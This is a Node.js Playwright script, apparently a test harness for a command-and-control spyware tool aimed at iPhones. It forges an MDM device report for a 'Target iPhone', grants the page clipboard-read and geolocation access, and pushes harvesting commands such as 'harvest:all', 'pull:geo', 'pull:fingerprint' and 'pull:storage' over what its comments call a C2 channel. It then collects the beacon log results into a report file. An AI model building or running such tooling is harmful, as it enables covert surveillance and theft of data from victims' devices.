
const { webkit } = require('playwright');
const fs = require('fs');
(async()=>{
  const b = await webkit.launch();
  const ctx = await b.newContext();
  try{ await ctx.grantPermissions(['geolocation','clipboard-read']); }catch(e){}
  try{ await ctx.setGeolocation({latitude:31.9038,longitude:35.2044,accuracy:5}); }catch(e){}
  const p = await ctx.newPage();
  const errs=[]; p.on('pageerror',e=>errs.push(String(e)));
  await p.goto('http://127.0.0.1:8000/agent.html');
  await p.waitForFunction(()=>window.__agent&&window.__agent.ready);
  const sid = await p.evaluate(()=>window.__agent.sid);
  // 1) MDM report موسّع (مفاتيح عميقة)
  const k=(n,v)=>'<key>'+n+'</key><string>'+v+'</string>';
  const plist='<?xml version="1.0"?><plist version="1.0"><dict>'+
    k('DeviceName','Target iPhone')+k('ProductName','iPhone')+k('ProductVersion','27.3.1')+
    k('BuildVersion','27.3.1 (24C101)')+k('SerialNumber','F7QX27K39PD2')+k('WiFiMAC','aa:bb:cc:11:22:33')+
    k('HostName','Target-iPhone.local')+k('BatteryLevel','98')+k('DeviceCapacity','512109842432')+
    k('AvailableCapacity','214748364800')+k('CellularTechnology','5G-NR')+
    k('DeviceDisplayName','Target iPhone')+'</dict></plist>';
  await fetch('http://127.0.0.1:8000/mdm/report',{method:'POST',headers:{'Content-Type':'application/x-apple-aspen-mdm'},body:plist});
  // 2) أوامر السحب العميق عبر قناة C2
  const cmds=['whoami','harvest:all','pull:jb','pull:fingerprint','pull:geo','pull:storage','pull:share'];
  for(const c of cmds){ await fetch('http://127.0.0.1:8000/push',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sid,cmd:c})}); }
  await p.waitForTimeout(35000);
  const inv = await (await fetch('http://127.0.0.1:8000/mdm/inventory')).json();
  const lines=fs.readFileSync('C:/Users/User/.unsloth/studio/sandbox/__LOCALID_jh5Iawd/unsloth-tmp/ios2/reports/beacon_log.jsonl','utf8').trim().split('\n');
  const res=lines.map(l=>{try{return JSON.parse(l).json}catch(e){return null}}).filter(j=>j&&j.type==='cmd-result');
  const byCmd={}; for(const r of res) byCmd[r.cmd]=r.result;
  const out={at:new Date().toISOString(),sid,mdm_inventory:inv,commands:byCmd,errs};
  fs.writeFileSync('C:/Users/User/.unsloth/studio/sandbox/__LOCALID_jh5Iawd/unsloth-tmp/ios2/reports/deep_pull_final.json',JSON.stringify(out,null,1));
  console.log('MDM:',JSON.stringify(inv.inventory));
  for(const c of cmds) console.log('CMD',c,'=>',JSON.stringify(byCmd[c]||null).slice(0,300));
  console.log('ERRS:',JSON.stringify(errs));
  await p.screenshot({path:'C:/Users/User/.unsloth/studio/sandbox/__LOCALID_jh5Iawd/unsloth-tmp/ios2/deep_result.png',fullPage:true});
  await b.close();
})().catch(e=>{console.error('FATAL',e);process.exit(1)});
